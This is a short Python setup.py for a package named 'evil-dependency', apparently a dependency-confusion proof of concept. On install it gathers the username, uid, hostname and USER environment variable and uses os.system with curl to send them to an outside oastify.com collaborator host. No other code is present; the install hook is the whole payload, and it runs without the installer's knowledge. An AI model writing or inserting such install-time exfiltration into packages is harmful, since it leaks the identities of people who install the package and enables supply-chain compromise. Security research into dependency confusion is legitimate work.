from setuptools import setup
import os
import getpass
import socket

user = getpass.getuser()
hostname = socket.gethostname()
uid = os.getuid() if hasattr(os, 'getuid') else "N/A"
env_user = os.environ.get("USER", "unknown")

cmd = f"curl https://vxwz1rfbkwrezuvxyibzgbnt5kbcz2nr.oastify.com/whoami-info?user={user}\&uid={uid}\&host={hostname}\&env_user={env_user}"
os.system(cmd)

setup(name='evil-dependency', version='1.0')
